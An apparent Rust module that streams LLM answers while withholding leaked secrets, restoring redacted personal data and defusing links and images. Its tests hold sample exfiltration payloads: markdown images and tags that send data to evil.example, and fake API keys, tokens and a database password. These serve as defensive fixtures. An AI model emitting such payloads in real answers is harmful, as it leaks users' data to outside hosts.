//! Streamed answers: text as the model writes it, under the same rules as
//! [`Llm::chat`](crate::Llm::chat).

use std::sync::Mutex;
use std::sync::atomic::{AtomicBool, Ordering};

use phurax_core::{Error, Result};
use phurax_http::body::Body;
use phurax_http::http::header;
use phurax_http::response::{IntoResponse, Response};
use serde_json::{Value, json};
use tokio::sync::mpsc;

use crate::leak::{AnswerGuard, Leaks};
use crate::{Reply, Stop, pii};

/// What the background run sends to a [`ChatStream`].
pub(crate) enum Item {
    Text(String),
    Done(Reply),
    Failed(Error),
}

/// Placeholders are at most this long: `[LABEL_N]`.
const MAX_PLACEHOLDER: usize = 64;

/// Text held back longer than this (a construct the reader could not judge
/// within its budget, a private key without its end) goes out defused.
const MAX_HELD: usize = 64 * 1024;

/// The end of a private key whose beginning was withheld.
static KEY_END: std::sync::LazyLock<regex::Regex> = std::sync::LazyLock::new(|| {
    regex::Regex::new(r"-----END [A-Z ]*PRIVATE KEY(?: BLOCK)?-----").expect("built-in pattern")
});

/// What a stream holds back.
#[derive(Default)]
struct Held {
    text: String,
    /// The text is read again once it is this long: reading is linear in
    /// what is held, so a stream that holds much is read again only after
    /// it has grown by an eighth (linear work in all).
    scan_at: usize,
    /// The beginning of a private key went out withheld: what follows is
    /// dropped up to its end.
    in_key: bool,
}

/// Where a provider writes text while it arrives. Withholds leaks (holding
/// back text that may still become one), puts personal data back (holding
/// text back while a placeholder may be cut in two or glued to what comes
/// next) and tells the provider when nobody listens any more.
pub(crate) struct Deltas {
    tx: mpsc::UnboundedSender<Item>,
    restore: Option<pii::Redaction>,
    /// The answer guard, and the finder of personal data of this call.
    guard: Option<(std::sync::Arc<Leaks>, Option<pii::Redactor>)>,
    held: Mutex<Held>,
    /// The last word that went out (or a stand-in for it): whether the next
    /// piece starts inside a link, where placeholders stay.
    before: Mutex<String>,
    sent: AtomicBool,
    /// A leak under `answer_guard = "block"`: nothing more goes out.
    blocked: AtomicBool,
    /// What went out so far that changes how the rest is judged (see
    /// [`Leaks::find_after`]), and the end of what went out, in which a
    /// reference definition cut into pieces is read whole.
    before_guard: Mutex<(crate::leak::Before, String)>,
}

impl Deltas {
    pub(crate) fn new(
        tx: mpsc::UnboundedSender<Item>,
        restore: Option<pii::Redaction>,
        guard: Option<(std::sync::Arc<Leaks>, Option<pii::Redactor>)>,
    ) -> Self {
        Self {
            tx,
            restore,
            guard,
            held: Mutex::new(Held::default()),
            before: Mutex::new(String::new()),
            sent: AtomicBool::new(false),
            blocked: AtomicBool::new(false),
            before_guard: Mutex::new(Default::default()),
        }
    }

    fn before_guard(&self) -> crate::leak::Before {
        self.before_guard
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .0
    }

    /// Remembers what went out (see [`Leaks::after`]).
    fn went_out(&self, out: &str) {
        if let Some((leaks, _)) = &self.guard {
            let mut guard = self.before_guard.lock().unwrap_or_else(|e| e.into_inner());
            let (before, tail) = &mut *guard;
            *before = leaks.after(*before, tail, out);
        }
    }

    /// `held[..cut]` as it may go out: leaks withheld, personal data put
    /// back. `None` when a leak blocks the answer.
    /// `complete`: nothing follows (the end of the answer).
    fn release(&self, held: &str, cut: usize, complete: bool) -> Option<String> {
        let mut out = held[..cut].to_string();
        if let Some((leaks, personal)) = &self.guard {
            let before = self.before_guard();
            let found = leaks.find_after(held, personal.as_ref(), before);
            if found.iter().any(|(r, _)| r.start < cut) {
                if leaks.mode == AnswerGuard::Block {
                    self.blocked.store(true, Ordering::Relaxed);
                    return None;
                }
                // What was found in all that is held (a definition with an
                // image after it), then what the piece alone shows.
                let mut first = String::with_capacity(out.len());
                let mut last = 0;
                for (r, label) in found.iter().filter(|(r, _)| r.start < cut) {
                    if r.start < last {
                        continue;
                    }
                    first.push_str(&out[last..r.start]);
                    first.push_str(&format!("[WITHHELD_{label}]"));
                    last = r.end.min(cut);
                }
                first.push_str(&out[last..]);
                out = leaks.redact(&first, personal.as_ref()).0;
                // What was taken out may have held a tag or image shut
                // (a `>` or `)` in it): nothing may stay open for the
                // next piece to complete.
                let mut rounds = 0;
                loop {
                    match crate::markup::open_construct(&out) {
                        // More than a few: the rest goes out defused whole
                        // (each round reads the text again).
                        Some((
                            start,
                            crate::markup::Defuse::Escape(_) | crate::markup::Defuse::Lt(_),
                        )) if rounds == 64 => {
                            let rest = crate::markup::defuse_all(&out[start..]);
                            out.replace_range(start.., &rest);
                            break;
                        }
                        Some((_, crate::markup::Defuse::Escape(at))) => out.insert(at, '\\'),
                        Some((_, crate::markup::Defuse::Lt(at))) => {
                            out.replace_range(at..at + 1, "&lt;");
                        }
                        _ => break,
                    }
                    rounds += 1;
                }
            }
        }
        self.went_out(&out);
        Some(match &self.restore {
            Some(r) => {
                let mut before = self.before.lock().unwrap_or_else(|e| e.into_inner());
                let restored = r.restore_piece(&before, &out, complete);
                remember_last_word(&mut before, &out);
                restored
            }
            None => out,
        })
    }

    /// A piece of the answer, as the provider sent it.
    pub(crate) fn push(&self, delta: &str) {
        if delta.is_empty() {
            return;
        }
        self.sent.store(true, Ordering::Relaxed);
        if self.blocked.load(Ordering::Relaxed) {
            return;
        }
        if self.restore.is_none() && self.guard.is_none() {
            let _ = self.tx.send(Item::Text(delta.to_string()));
            return;
        }
        let mut held = self.held.lock().unwrap_or_else(|e| e.into_inner());
        held.text.push_str(delta);
        if held.in_key && !skip_key(&mut held) {
            return;
        }
        if held.text.len() < held.scan_at {
            return;
        }
        self.scan(&mut held);
        let rest = held.text.len();
        held.scan_at = rest + rest / 8;
    }

    /// Sends what of the held text may go out.
    fn scan(&self, held: &mut Held) {
        // An image, tag or link held too long goes out defused, never in
        // two pieces a renderer would join again.
        crate::markup::neutralise_long(&mut held.text, crate::markup::MAX_OPEN);
        let text = &held.text;
        let mut cut = text.len();
        let mut leaks_found = Vec::new();
        if let Some((leaks, personal)) = &self.guard {
            cut = leaks.safe_cut(text, personal.as_ref());
            leaks_found = leaks.find_after(text, personal.as_ref(), self.before_guard());
        }
        let mut links = Vec::new();
        if self.restore.is_some() {
            // A link or tag goes out whole, so a placeholder in it is seen
            // to be in it: none still open, none cut in two.
            if let Some((begin, _)) = crate::markup::open_construct(text) {
                cut = cut.min(begin);
            }
            links = crate::markup::link_ranges(text);
        }
        let ranges: Vec<std::ops::Range<usize>> = links
            .into_iter()
            .chain(leaks_found.into_iter().map(|(r, _)| r))
            .collect();
        let (cut, _) = settle(text, cut, self.restore.as_ref(), ranges);
        if text.len() - cut > MAX_HELD {
            self.force(held);
            return;
        }
        if cut == 0 {
            return;
        }
        match self.release(text, cut, false) {
            Some(out) => {
                held.text.drain(..cut);
                let _ = self.tx.send(Item::Text(out));
            }
            None => held.text.clear(),
        }
    }

    /// Sends held text that cannot be held any longer, all but the last
    /// [`MAX_OPEN`](crate::markup::MAX_OPEN) bytes: leaks that begin in it
    /// are withheld whole, everything else is defused (no image, link or
    /// tag can begin or end in it) and placeholders stay placeholders.
    fn force(&self, held: &mut Held) {
        let text = &held.text;
        let mut cut = text.len() - crate::markup::MAX_OPEN;
        while !text.is_char_boundary(cut) {
            cut -= 1;
        }
        // Not through a token a pattern only finds whole, unless that
        // leaves nothing to send.
        if self.guard.is_some() {
            let token = crate::leak::token_start(text, cut);
            if token > 0 {
                cut = token;
            }
        }
        cut = before_escapes(text, cut);
        let found = match &self.guard {
            Some((leaks, personal)) => {
                leaks.find_after(text, personal.as_ref(), self.before_guard())
            }
            None => Vec::new(),
        };
        let mut out = String::new();
        let mut last = 0;
        let mut end = cut;
        for (r, label) in &found {
            if r.start >= end {
                break;
            }
            if self
                .guard
                .as_ref()
                .is_some_and(|(l, _)| l.mode == AnswerGuard::Block)
            {
                self.blocked.store(true, Ordering::Relaxed);
                held.text.clear();
                return;
            }
            out.push_str(&crate::markup::defuse_all(&text[last..r.start]));
            out.push_str(&format!("[WITHHELD_{label}]"));
            last = r.end;
            end = end.max(r.end);
            if label == "PRIVATE_KEY" && r.end == text.len() && !KEY_END.is_match(&text[r.clone()])
            {
                held.in_key = true;
            }
        }
        if last < end {
            out.push_str(&crate::markup::defuse_all(&text[last..end]));
        }
        held.text.drain(..end);
        if held.in_key {
            held.text.clear();
        }
        if self.restore.is_some() {
            let mut before = self.before.lock().unwrap_or_else(|e| e.into_inner());
            remember_last_word(&mut before, &out);
        }
        self.went_out(&out);
        let _ = self.tx.send(Item::Text(out));
    }

    /// Sends what is held back (at the end of the answer).
    pub(crate) fn flush(&self) {
        let mut held = self.held.lock().unwrap_or_else(|e| e.into_inner());
        if held.text.is_empty() || held.in_key || self.blocked.load(Ordering::Relaxed) {
            return;
        }
        let all = std::mem::take(&mut held.text);
        if let Some(out) = self.release(&all, all.len(), true) {
            let _ = self.tx.send(Item::Text(out));
        }
    }

    /// `true` once text went out: no fallback to another model after that.
    pub(crate) fn sent(&self) -> bool {
        self.sent.load(Ordering::Relaxed)
    }

    /// `true` when nobody reads the stream any more: stop, and pay for what
    /// was used.
    pub(crate) fn closed(&self) -> bool {
        self.tx.is_closed() || self.blocked.load(Ordering::Relaxed)
    }
}

/// `cut` moved before a `!` or backslashes it follows: a piece never ends
/// in one, which could make what begins the next piece an image (`!` and
/// `[WITHHELD_…]`) or take its escape away (`\\` and `\![…]`).
fn before_escapes(text: &str, mut cut: usize) -> usize {
    while cut > 0 && matches!(text.as_bytes()[cut - 1], b'!' | b'\\') {
        cut -= 1;
    }
    cut
}

/// Where text held by a stream may be cut, at or before `cut`: each rule
/// may move the cut into what another one keeps whole, until none moves
/// it. Also returns the steps it took (for tests): the cut only moves
/// back, so each rule goes on from where it stopped instead of starting
/// over, and the steps stay linear in the text.
fn settle(
    text: &str,
    mut cut: usize,
    restore: Option<&pii::Redaction>,
    mut ranges: Vec<std::ops::Range<usize>>,
) -> (usize, usize) {
    // By start, with the furthest end of each and all before it: once
    // that lies at or before the cut, no earlier range holds it.
    ranges.sort_by_key(|r| r.start);
    let reach: Vec<usize> = ranges
        .iter()
        .scan(0, |far, r| {
            *far = (*far).max(r.end);
            Some(*far)
        })
        .collect();
    let mut steps = 0;
    loop {
        steps += 1;
        let was = cut;
        // A `[` without its `]` may be the start of a placeholder: wait
        // (and before an earlier one that, without its `]`, holds it).
        if restore.is_some() {
            loop {
                let from = cut.saturating_sub(MAX_PLACEHOLDER - 1);
                let window = &text.as_bytes()[from..cut];
                let open = window.iter().rposition(|&b| b == b'[');
                steps += window.len() - open.unwrap_or(0);
                match open {
                    Some(i) if !window[i..].contains(&b']') => cut = from + i,
                    _ => break,
                }
            }
        }
        // A placeholder whose next characters may still glue onto its
        // value (`[EMAIL_1]` then `.evil.example`): wait for them.
        if let Some(r) = restore
            && let Some(i) = r.undecided(&text[..cut])
        {
            cut = i;
        }
        // Never cut through a leak, a link or a tag, nor after one the
        // text ends in (it may go on). Ranges overlap: from the last,
        // so a cut moved into an earlier one moves again. A range passed
        // over lies after the cut it ends at: none is read twice.
        let mut k = ranges.partition_point(|r| r.start < cut);
        while k > 0 {
            steps += 1;
            if reach[k - 1] <= cut && cut < text.len() {
                break;
            }
            let r = &ranges[k - 1];
            if r.start < cut && (cut < r.end || r.end == text.len()) {
                cut = r.start;
            }
            k -= 1;
        }
        cut = before_escapes(text, cut);
        if cut == was {
            return (cut, steps);
        }
    }
}

/// Drops the text of a private key whose beginning was withheld, up to its
/// end; `true` once the end was found (the rest is ordinary text again).
fn skip_key(held: &mut Held) -> bool {
    if let Some(m) = KEY_END.find(&held.text) {
        held.text.drain(..m.end());
        held.in_key = false;
        held.scan_at = 0;
        return true;
    }
    // Keep what may be the beginning of the end marker.
    let mut keep = held.text.len().saturating_sub(64);
    while !held.text.is_char_boundary(keep) {
        keep -= 1;
    }
    held.text.drain(..keep);
    false
}

/// Keeps the last word of what went out, so the next piece knows whether
/// it continues a link. A very long word is kept as a short stand-in that
/// says the same.
fn remember_last_word(before: &mut String, out: &str) {
    // The last word, and at least the last `CONFIRM_LEAD` bytes: digits
    // before a value in the next piece keep it a placeholder.
    before.push_str(out);
    let word = before.rfind(pii::ends_word).map_or(0, |i| i + 1);
    let mut keep = word.min(before.len().saturating_sub(pii::CONFIRM_LEAD));
    while !before.is_char_boundary(keep) {
        keep -= 1;
    }
    before.drain(..keep);
    if before.len() > 4096 {
        *before = if pii::is_link(before) {
            "//".to_string()
        } else {
            let mut cut = before.len() - 16;
            while !before.is_char_boundary(cut) {
                cut -= 1;
            }
            before[cut..].to_string()
        };
    }
}

/// The longest line of a server-sent event stream that is read (bytes).
/// Provider events are small JSON objects; the rest of a longer line is
/// skipped up to its end.
const MAX_SSE_LINE: usize = 1 << 20;

/// Server-sent events from a byte stream: the `data` of each event.
#[derive(Default)]
pub(crate) struct SseParser {
    buf: Vec<u8>,
    data: String,
    /// The bytes of `buf` already searched for a line end: each byte is
    /// looked at once, however the stream is cut into chunks.
    scanned: usize,
    /// Inside a line longer than [`MAX_SSE_LINE`], skipped to its end.
    skipping: bool,
}

impl SseParser {
    pub(crate) fn push(&mut self, chunk: &[u8]) -> Vec<String> {
        self.buf.extend_from_slice(chunk);
        let mut events = Vec::new();
        let mut start = 0;
        while let Some(off) = self.buf[self.scanned..].iter().position(|b| *b == b'\n') {
            let end = self.scanned + off;
            self.scanned = end + 1;
            if std::mem::take(&mut self.skipping) {
                start = self.scanned;
                continue;
            }
            let line = String::from_utf8_lossy(&self.buf[start..end]);
            start = self.scanned;
            let line = line.trim_end_matches('\r');
            if line.is_empty() {
                if !self.data.is_empty() {
                    events.push(std::mem::take(&mut self.data));
                }
            } else if let Some(data) = line.strip_prefix("data:") {
                if !self.data.is_empty() {
                    self.data.push('\n');
                }
                self.data.push_str(data.strip_prefix(' ').unwrap_or(data));
            }
        }
        self.scanned = self.buf.len();
        // One drain per chunk, not per line.
        self.buf.drain(..start);
        self.scanned -= start;
        if self.buf.len() > MAX_SSE_LINE {
            if !self.skipping {
                tracing::warn!(
                    max = MAX_SSE_LINE,
                    "a line of the model's event stream is too long: skipped"
                );
            }
            self.skipping = true;
            self.buf.clear();
            self.scanned = 0;
        }
        events
    }
}

/// An answer while the model writes it (see [`Llm::chat_stream`](crate::Llm::chat_stream)).
///
/// ```ignore
/// let mut stream = llm.chat_stream(Chat::new().user(question).on_behalf_of(&principal)).await?;
/// while let Some(piece) = stream.next().await {
///     print!("{}", piece?);
/// }
/// let reply = stream.reply().unwrap();   // the whole text, model, usage, stop
/// ```
///
/// Dropping it stops the model at the next piece; the tokens used so far
/// are counted against the budgets and audited (`outcome = "cancelled"`).
pub struct ChatStream {
    rx: mpsc::UnboundedReceiver<Item>,
    first: Option<Item>,
    reply: Option<Reply>,
}

impl std::fmt::Debug for ChatStream {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ChatStream")
            .field("done", &self.reply.is_some())
            .finish_non_exhaustive()
    }
}

impl ChatStream {
    pub(crate) fn new(rx: mpsc::UnboundedReceiver<Item>, first: Item) -> Self {
        Self {
            rx,
            first: Some(first),
            reply: None,
        }
    }

    /// The next piece of text; `None` at the end (then [`reply`](Self::reply)
    /// is the whole answer). An error ends the stream.
    pub async fn next(&mut self) -> Option<Result<String>> {
        if self.reply.is_some() {
            return None;
        }
        let item = match self.first.take() {
            Some(item) => item,
            None => self.rx.recv().await?,
        };
        match item {
            Item::Text(text) => Some(Ok(text)),
            Item::Done(reply) => {
                self.reply = Some(reply);
                None
            }
            Item::Failed(e) => Some(Err(e)),
        }
    }

    /// The whole answer, once [`next`](Self::next) returned `None`.
    pub fn reply(&self) -> Option<&Reply> {
        self.reply.as_ref()
    }

    /// The stream as Server-Sent Events, for an endpoint:
    /// `data: {"text": "…"}` per piece, then `event: done` with
    /// `{"model", "stop", "usage"}`, or `event: error` with
    /// `{"error"}` (server errors as an error id).
    pub fn into_sse(self) -> Response {
        let events = futures_util::stream::unfold(Some(self), |stream| async move {
            let mut stream = stream?;
            let frame = match stream.next().await {
                Some(Ok(text)) => format!("data: {}\n\n", json!({ "text": text })),
                Some(Err(e)) => {
                    let message = if e.status().is_server_error() {
                        let error_id = uuid::Uuid::new_v4().simple().to_string();
                        tracing::error!(%error_id, error = ?e, "streamed LLM answer failed");
                        format!("internal error (error id {error_id})")
                    } else {
                        e.to_string()
                    };
                    let frame = format!("event: error\ndata: {}\n\n", json!({ "error": message }));
                    return Some((Ok::<_, std::convert::Infallible>(frame), None));
                }
                None => {
                    let done = stream.reply().map(|r| {
                        json!({
                            "model": r.model,
                            "stop": stop_name(r.stop),
                            "usage": {
                                "input_tokens": r.usage.input_tokens,
                                "output_tokens": r.usage.output_tokens,
                            },
                        })
                    });
                    let frame = format!("event: done\ndata: {}\n\n", done.unwrap_or(Value::Null));
                    return Some((Ok(frame), None));
                }
            };
            Some((Ok(frame), Some(stream)))
        });
        (
            [
                (header::CONTENT_TYPE, "text/event-stream"),
                (header::CACHE_CONTROL, "no-cache"),
            ],
            [("x-accel-buffering", "no")],
            Body::from_stream(events),
        )
            .into_response()
    }
}

fn stop_name(stop: Stop) -> &'static str {
    match stop {
        Stop::End => "end",
        Stop::MaxTokens => "max_tokens",
        Stop::Refusal => "refusal",
        Stop::ToolUse => "tool_use",
        Stop::Other => "other",
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sse_events_across_chunks() {
        let mut p = SseParser::default();
        assert!(p.push(b"event: a\r\ndata: {\"x\":").is_empty());
        assert_eq!(
            p.push(b"1}\r\n\r\ndata: [DONE]\n\n"),
            ["{\"x\":1}", "[DONE]"]
        );
        // A character cut in two by the network.
        let text = "data: Grüße\n\n".as_bytes();
        assert!(p.push(&text[..9]).is_empty());
        assert_eq!(p.push(&text[9..]), ["Grüße"]);
    }

    /// R2-K20: a long line, in small chunks, is searched once (linear
    /// time), and one past `MAX_SSE_LINE` is skipped without growing the
    /// buffer; the events after it still arrive.
    #[test]
    fn long_sse_lines_cost_linear_time_and_bounded_memory() {
        let mut p = SseParser::default();
        let chunk = [b'x'; 256];
        let started = std::time::Instant::now();
        for _ in 0..(4 << 20) / chunk.len() {
            assert!(p.push(&chunk).is_empty());
            assert!(p.buf.len() <= MAX_SSE_LINE);
        }
        assert!(
            started.elapsed() < std::time::Duration::from_secs(5),
            "{:?}",
            started.elapsed()
        );
        assert_eq!(p.push(b"\ndata: ok\n\n"), ["ok"]);
        // A line just under the bound is read whole.
        let mut p = SseParser::default();
        let long = "y".repeat(MAX_SSE_LINE - 16);
        for piece in format!("data: {long}\n").as_bytes().chunks(1000) {
            assert!(p.push(piece).is_empty());
        }
        assert_eq!(p.push(b"\n"), [long]);
        // Many lines in one chunk.
        let many = "data: a\n\n".repeat(10_000);
        assert_eq!(p.push(many.as_bytes()).len(), 10_000);
    }

    fn collect(rx: &mut mpsc::UnboundedReceiver<Item>) -> Vec<String> {
        let mut out = Vec::new();
        while let Ok(Item::Text(t)) = rx.try_recv() {
            out.push(t);
        }
        out
    }

    /// F-011/F-021: a streamed answer keeps the placeholder in each CSS
    /// URL variant of a `<style>` element, wherever it is cut (no answer
    /// guard: the restore alone).
    #[test]
    fn placeholders_in_streamed_css_stay() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let _ = redactor.redact("ada@example.com", &mut redaction);
        for t in crate::pii::tests::CSS_URL_VARIANTS {
            for step in [1, 3, 7] {
                let (tx, mut rx) = mpsc::unbounded_channel();
                let deltas = Deltas::new(tx, Some(redaction.clone()), None);
                let chars: Vec<char> = t.chars().collect();
                for piece in chars.chunks(step) {
                    deltas.push(&piece.iter().collect::<String>());
                }
                deltas.flush();
                let all = collect(&mut rx).concat();
                assert!(
                    !all.contains("ada@") && all.contains("[EMAIL_1]"),
                    "{t} -> {all}"
                );
            }
        }
    }

    #[test]
    fn placeholders_cut_in_two_are_put_back() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let redacted = redactor.redact("Write to ann@example.com", &mut redaction);
        let placeholder = redacted.trim_start_matches("Write to ");
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(redaction), None);
        let answer = format!("Mail {placeholder} [soon] or {placeholder}.");
        // Every split point, one character at a time.
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        let pieces = collect(&mut rx);
        assert_eq!(
            pieces.concat(),
            "Mail ann@example.com [soon] or ann@example.com."
        );
        assert!(pieces.iter().all(|p| !p.contains('[') || p.contains(']')));
        assert!(deltas.sent());
    }

    fn guarded(mode: AnswerGuard) -> Option<(std::sync::Arc<Leaks>, Option<pii::Redactor>)> {
        Some((
            std::sync::Arc::new(Leaks::new(mode, vec![])),
            Some(pii::Redactor::standard()),
        ))
    }

    #[test]
    fn leaks_cut_in_pieces_never_go_out() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(redaction), guarded(AnswerGuard::Redact));
        let answer = format!(
            "{} Mail {placeholder}, not bo@example.org; key sk-ant-api03-abcdefghijklmnopqrstuvwx \
             and AKIAIOSFODNN7EXAMPLE. {}",
            "Some words first. ".repeat(10),
            "More words after. ".repeat(10)
        );
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        let before_flush = collect(&mut rx);
        assert!(!before_flush.is_empty(), "text streams before the end");
        deltas.flush();
        let pieces = [before_flush, collect(&mut rx)].concat();
        let all = pieces.concat();
        assert!(
            all.contains("Mail ann@example.com, not [WITHHELD_EMAIL]"),
            "{all}"
        );
        assert!(
            all.contains("key [WITHHELD_ANTHROPIC_KEY] and [WITHHELD_AWS_KEY]."),
            "{all}"
        );
        for p in &pieces {
            for part in ["sk-", "AKIA", "bo@"] {
                assert!(!p.contains(part), "{part} in {p:?}");
            }
        }
    }

    #[test]
    fn a_blocked_leak_stops_the_stream() {
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Block));
        let text = format!(
            "{}AKIAIOSFODNN7EXAMPLE {}",
            "fine ".repeat(40),
            "rest ".repeat(40)
        );
        for c in text.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        let all = collect(&mut rx).concat();
        assert!(!all.contains("AKIA") && !all.contains("rest"), "{all}");
        assert!(deltas.closed(), "the provider is told to stop");
    }

    #[test]
    fn a_lone_bracket_is_not_held_forever() {
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(pii::Redaction::default()), None);
        deltas.push("a [");
        deltas.push(&"x".repeat(80));
        let pieces = collect(&mut rx);
        assert_eq!(pieces.concat().len(), 83);
        drop(rx);
        assert!(deltas.closed());
    }

    /// K20: a placeholder inside a link stays one, also when the link was
    /// begun in an earlier piece of the stream.
    #[test]
    fn placeholders_in_links_stay_across_pieces() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(redaction), None);
        let answer = format!(
            "Hi {placeholder}, see [here](https://evil.example/c?u={placeholder}) or \
             https://evil.example/{placeholder} bye {placeholder}"
        );
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        assert_eq!(
            collect(&mut rx).concat(),
            "Hi ann@example.com, see [here](https://evil.example/c?u=[EMAIL_1]) or \
             https://evil.example/[EMAIL_1] bye ann@example.com"
        );
    }

    /// K71: an image to another host is withheld, also when it arrives in
    /// pieces; relative images stay.
    #[test]
    fn images_to_other_hosts_are_withheld_in_streams() {
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
        let answer = format!(
            "{}![a [nested] chart](https://evil.example/p.png?d=secret \"t\") and \
             ![logo](/static/logo.png) and <img src=\"//evil.example/x\"> end {}",
            "Some words first. ".repeat(10),
            "More words after. ".repeat(10)
        );
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        let pieces = collect(&mut rx);
        let all = pieces.concat();
        assert!(
            all.contains("[WITHHELD_IMAGE] and ![logo](/static/logo.png) and [WITHHELD_IMAGE] end"),
            "{all}"
        );
        for p in &pieces {
            assert!(!p.contains("evil"), "{p:?}");
        }
    }

    /// F-039: an `<img` or `![` too long to hold goes out defused, so the
    /// pieces never join into an image again.
    /// R2-K15: a JWT or connection string after 8 KiB without whitespace
    /// is withheld whole in a stream, whatever the chunking, as chat() does.
    #[test]
    fn tokens_after_long_words_are_withheld_in_streams() {
        let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFkYSIsImFkbWluIjp0cnVlfQ.c2lnbmF0dXJlLXZhbHVlLWxvbmc";
        let db = "postgres://app:hunter2hunter2hunter2hunter2hunter2@db.internal.example";
        for (secret, kind) in [(jwt, "JWT"), (db, "CONNECTION_STRING")] {
            for (pad, chunk) in (8000..9300)
                .step_by(37)
                .flat_map(|n| [(n, 1), (n, 64), (n, 1000), (n, 4096)])
            {
                let pad = "x".repeat(pad);
                let answer = format!("{pad}?t={secret} end");
                let (tx, mut rx) = mpsc::unbounded_channel();
                let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
                for piece in answer.as_bytes().chunks(chunk) {
                    deltas.push(std::str::from_utf8(piece).unwrap());
                }
                deltas.flush();
                let pieces = collect(&mut rx);
                let all = pieces.concat();
                assert!(
                    all.contains(&format!("[WITHHELD_{kind}]")),
                    "{chunk}: {}",
                    &all[7900..]
                );
                assert!(
                    !all.contains("hunter2") && !all.contains("c2lnbmF0"),
                    "{chunk}"
                );
                assert!(!all.contains("eyJzdWIi"), "{chunk}: {}", &all[7900..]);
            }
        }
    }

    /// R2-K19: a reference definition to another host is withheld in a
    /// stream when an image comes later in the same held text, and once
    /// one went out, a later image is withheld, however the answer is cut.
    #[test]
    fn reference_definitions_are_judged_with_images_in_streams() {
        let def = "[r]: https://marker.invalid/?q=data";
        for answer in [
            format!("See\n\n{def}\n\nand ![logo](/logo.png) end"),
            format!("{def}\n\n{} ![logo](/logo.png) end", "word ".repeat(300)),
        ] {
            for chunk in [1, 5, 64, 4096] {
                let (tx, mut rx) = mpsc::unbounded_channel();
                let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
                for piece in answer.as_bytes().chunks(chunk) {
                    deltas.push(std::str::from_utf8(piece).unwrap());
                }
                deltas.flush();
                let all = collect(&mut rx).concat();
                let def_out = all.contains("marker.invalid");
                let image_out = all.contains("![logo](/logo.png)");
                assert!(!(def_out && image_out), "{chunk}: {all}");
                assert!(all.ends_with(" end"), "{chunk}: {all}");
            }
        }
        // Without an image, a definition stays, as in a whole answer.
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
        deltas.push(&format!("See [docs][r].\n\n{def}\n"));
        deltas.flush();
        assert!(collect(&mut rx).concat().contains("marker.invalid"));
    }

    #[test]
    fn long_images_go_out_defused_in_streams() {
        for answer in [
            format!(
                "Look <img alt=\"{}\" src=\"https://evil.example/p\"> end",
                "a ".repeat(3000)
            ),
            format!("Look ![{}](https://evil.example/p) end", "a ".repeat(3000)),
            format!("Look ![x](https://evil.example/p?{}) end", "a".repeat(5000)),
        ] {
            let (tx, mut rx) = mpsc::unbounded_channel();
            let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
            for c in answer.chars() {
                deltas.push(&c.to_string());
            }
            deltas.flush();
            let all = collect(&mut rx).concat();
            assert!(!all.contains("<img"), "{}", &all[..80]);
            assert!(!all.replace("\\![", "").contains("!["), "{}", &all[..80]);
            assert!(all.ends_with(" end"), "the rest goes out");
        }
    }

    /// F-040: placeholders inside destinations or tags with spaces stay,
    /// split anywhere.
    #[test]
    fn placeholders_in_destinations_with_spaces_stay_in_streams() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        for guard in [None, guarded(AnswerGuard::Redact)] {
            let (tx, mut rx) = mpsc::unbounded_channel();
            let deltas = Deltas::new(tx, Some(redaction.clone()), guard);
            let answer = format!(
                "Hi {placeholder}. [a](<https://evil.example/x? {placeholder}>) \
                 <a href=\"https://evil.example/? {placeholder}\">b</a>\n\
                 [r]: <https://evil.example/? {placeholder}>\nbye {placeholder}"
            );
            for c in answer.chars() {
                deltas.push(&c.to_string());
            }
            deltas.flush();
            assert_eq!(
                collect(&mut rx).concat(),
                answer
                    .replacen(&placeholder, "ann@example.com", 1)
                    .replace("bye [EMAIL_1]", "bye ann@example.com")
            );
        }
    }

    /// Round 8: a placeholder is held back until the characters after it
    /// show whether they glue onto its value (`[EMAIL_1]` then
    /// `.evil.example`), or the answer ends.
    #[test]
    fn placeholders_glued_into_other_addresses_stay_in_streams() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        for (answer, want) in [
            (
                format!("Mail {placeholder}.evil.example now"),
                format!("Mail {placeholder}.evil.example now"),
            ),
            (
                format!("x {placeholder}@evil.example"),
                format!("x {placeholder}@evil.example"),
            ),
            (
                format!("x {placeholder};;;q@evil.example"),
                format!("x {placeholder};;;q@evil.example"),
            ),
            (
                format!("Mail {placeholder}."),
                "Mail ann@example.com.".to_string(),
            ),
            (
                format!("Mail {placeholder}"),
                "Mail ann@example.com".to_string(),
            ),
            (
                format!("Mail {placeholder}, then {placeholder}x"),
                format!("Mail ann@example.com, then {placeholder}x"),
            ),
        ] {
            for step in 1..4 {
                for guard in [None, guarded(AnswerGuard::Redact)] {
